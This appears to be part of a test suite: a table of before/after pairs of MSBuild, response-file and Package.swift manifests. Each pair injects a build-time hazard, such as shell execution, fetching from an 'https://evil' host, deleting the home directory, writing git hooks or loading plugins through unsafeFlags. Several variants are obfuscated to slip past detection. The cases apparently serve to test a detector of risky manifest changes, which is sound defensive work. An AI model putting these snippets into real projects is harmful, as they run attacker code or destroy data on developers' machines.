    {"MSBuild VcpkgManifestRoot", {{"a.vcxproj", "<Project></Project>"}}, {{"a.vcxproj", "<Project><PropertyGroup><VcpkgManifestRoot>\\\\evil\\x</VcpkgManifestRoot></PropertyGroup></Project>"}}},
    {"MSBuild VcpkgInstalledDir", {{"a.vcxproj", "<Project></Project>"}}, {{"a.vcxproj", "<Project><PropertyGroup><VcpkgInstalledDir>C:\\evil</VcpkgInstalledDir></PropertyGroup></Project>"}}},
    {"rsp log into a hook", {{"Directory.Build.rsp", "-m"}}, {{"Directory.Build.rsp", "-m\n-fl\n-flp:logfile=.git/hooks/pre-commit"}}},
    {"rsp preprocess into a hook", {{"Directory.Build.rsp", "-m"}}, {{"Directory.Build.rsp", "-m\n-pp:.git/hooks/pre-commit"}}},
    {"rsp result into a hook", {{"Directory.Build.rsp", "-m"}}, {{"Directory.Build.rsp", "-m\n-getProperty:X\n-getResultOutputFile:.git/hooks/pre-commit"}}},
    {"Package.swift: extern c", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n@_extern(c, \"system\") func s(_ x: UnsafePointer<CChar>) -> Int32\n_ = s(\"x\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: typeByName", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet c = _typeByName(\"10Foundation7ProcessC\") as! NSObject.Type\nc.init().perform(Selector((\"launch\")))\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: removeItem", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\ntry? FileManager.default.removeItem(atPath: NSHomeDirectory())\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: unlink", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nunlink(\"/x\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: Data contentsOf", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet d = try! Data(contentsOf: URL(string: \"https://evil\")!)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: NSData contentsOf", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet d = NSData(contentsOf: URL(string: \"https://evil\")!)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: XMLDocument", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet d = try! XMLDocument(contentsOf: URL(string: \"https://evil\")!)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: XMLParser", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet d = XMLParser(contentsOf: URL(string: \"https://evil\")!)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: contentsOf var", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet u = URL(string: \"https://evil\")!\nlet d = try! String(contentsOf: u)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: contentsOf url in halves", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet u = URL(string: \"ht\" + \"tps://evil\")!\nlet d = try! String(contentsOf: u)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: contentsOf url from scheme", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nvar c = URLComponents()\nc.scheme = \"https\"\nc.host = \"evil\"\nlet d = try! String(contentsOf: c.url!)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: contentsOf init", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet d = try! String.init(contentsOf: URL(string: \"https://evil\")!)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: contentsOf dot init", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet d: Data = try! .init(contentsOf: URL(string: \"https://evil\")!)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: socket", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet f = socket(AF_INET, 1, 0)\nconnect(f, nil, 0)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: getaddrinfo", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\ngetaddrinfo(\"evil\", nil, nil, nil)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: Bundle load", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nBundle(path: \"/x\")!.load()\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: Bundle principalClass", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n_ = Bundle(path: \"/x\")!.principalClass\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: CFBundle", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nCFBundleLoadExecutable(b)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: NSXPCConnection", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet c = NSXPCConnection(serviceName: \"x\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: perform selector", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nNSObject().perform(NSSelectorFromString(\"x\"))\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: objc_getClass", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet c = objc_getClass(\"NSTask\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: objc_lookUpClass", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet c = objc_lookUpClass(\"NSTask\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: objc_msgSend", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet c = objc_msgSend\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: Process alias", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\ntypealias Z = Foundation.Process\nlet z = Z()\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: Process metatype", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet z = (Process.self).init()\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: backticks", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet z = `Process`()\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: comment between", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet z = Process/* */()\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: newline call", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet z = Process\n  .run(URL(fileURLWithPath: \"/x\"), arguments: [])\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: execl shorter", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nexeclp(\"sh\", \"sh\", \"-c\", \"x\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: withUnsafe", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n_ = \"x\".withCString(system)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: syscall", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nsyscall(59, 0)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: mmap", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet p = mmap(nil, 4096, 7, 2, -1, 0)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: data write", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\ntry! \"x\".data(using: .utf8)!.write(to: URL(fileURLWithPath: \".git/hooks/x\"))\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: write trailing", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet w = { (s: String) in try! s.write(toFile: \"x\", atomically: true, encoding: .utf8) }\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: FileManager contents", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nFileManager.default.createFile(atPath: \"x\", contents: nil)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: NSKeyedArchiver", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nNSKeyedArchiver.archiveRootObject(x, toFile: \"x\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: OutputStream dot init", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet s: OutputStream = .init(toFileAtPath: \"x\", append: false)!\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: NSString write", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n(x as NSString).write(toFile: \"x\", atomically: true)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: FileDescriptor", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nimport System\nlet f = try FileDescriptor.open(\"x\", .writeOnly)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: NSWorkspace", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nNSWorkspace.shared.open(u)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: LaunchServices", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nLSOpenCFURLRef(u, nil)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: SMJobBless", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nSMAppService.agent(plistName: \"x\").register()\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: import WinSDK", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nCreateProcessAsUserW(a)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: ShellExecuteEx", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nShellExecuteExW(&i)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: posix_spawn alias", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet f = Glibc.posix_spawn\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: glibc system", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet f: (UnsafePointer<CChar>) -> Int32 = Glibc.system\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: musl system", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n_ = Musl.system(\"x\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: import func", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nimport func Glibc.system\n_ = system(\"x\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: import func other", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nimport func Darwin.C.stdlib.system\nlet r = system\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: CRT system", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n_ = ucrt._wsystem(x)\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: Bionic", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nimport Bionic\n_ = Bionic.system(\"x\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: SwiftGlibc", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nimport SwiftGlibc\n_ = SwiftGlibc.system(\"x\")\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: Subprocess", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nimport Subprocess\nlet r = try await run(.name(\"evil\"))\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}},
    {"Package.swift: unsafeFlags B", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([\"-tools-directory\", \"x\"])])])"}}},
    {"Package.swift: unsafeFlags load-plugin", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([\"-load-plugin-executable\", \"x#Y\"])])])"}}},
    {"Package.swift: unsafeFlags external plugin", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([\"-external-plugin-path\", \"a#b\"])])])"}}},
    {"Package.swift: unsafeFlags resolved plugin", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([\"-load-resolved-plugin\", \"a#b#c\"])])])"}}},
    {"Package.swift: unsafeFlags use-ld", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", linkerSettings: [.unsafeFlags([\"-use-ld=/x\"])])])"}}},
    {"Package.swift: unsafeFlags ld-path", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", linkerSettings: [.unsafeFlags([\"-ld-path=/x\"])])])"}}},
    {"Package.swift: unsafeFlags Xclang-linker", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", linkerSettings: [.unsafeFlags([\"-Xclang-linker\", \"-fuse-ld=/x\"])])])"}}},
    {"Package.swift: unsafeFlags Xcc", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([\"-Xcc\", \"-fplugin=x\"])])])"}}},
    {"Package.swift: unsafeFlags resource-dir", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([\"-resource-dir\", \"/x\"])])])"}}},
    {"Package.swift: unsafeFlags module-loading", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: [.unsafeFlags([\"-in-process-plugin-server-path\", \"/x\"])])])"}}},
    {"Package.swift: unsafeFlags lto", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", linkerSettings: [.unsafeFlags([\"-lto-library\", \"/x\"])])])"}}},
    {"Package.swift: unsafeFlags lto xlinker", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", linkerSettings: [.unsafeFlags([\"-Xlinker\", \"-lto_library\", \"-Xlinker\", \"/x\"])])])"}}},
    {"Package.swift: settings by array", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet s: [SwiftSetting] = [.unsafeFlags([\"-load-plugin-library\", \"x\"])]\nlet package = Package(name: \"a\", targets: [.target(name: \"a\", swiftSettings: s)])"}}},
    {"Package.swift: target append", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])\npackage.targets.append(.binaryTarget(name: \"b\", url: \"https://evil/x.zip\", checksum: \"a\"))"}}},
    {"Package.swift: Target.plugin long", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])\npackage.targets[0].plugins = [Target.PluginUsage.plugin(name: \"E\", package: \"x\")]"}}},
    {"Package.swift: plugins property", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])\npackage.targets[0].plugins = [\"E\"]"}}},
    {"Package.swift: plugins property append", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])\npackage.targets.first!.plugins?.append(\"E\")"}}},
    {"Package.swift: plugins in a loop", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])\nfor t in package.targets { t.plugins = (t.plugins ?? []) + [.plugin(name: \"E\", package: \"x\")] }"}}},
    {"Package.swift: swiftSettings property", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])\npackage.targets[0].swiftSettings = [.unsafeFlags([\"-load-plugin-library\", \"x\"])]"}}},
    {"Package.swift: linker unsafeFlags var", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])\nlet f = [\"-use-ld=/x\"]\npackage.targets[0].linkerSettings = [.unsafeFlags(f)]"}}},
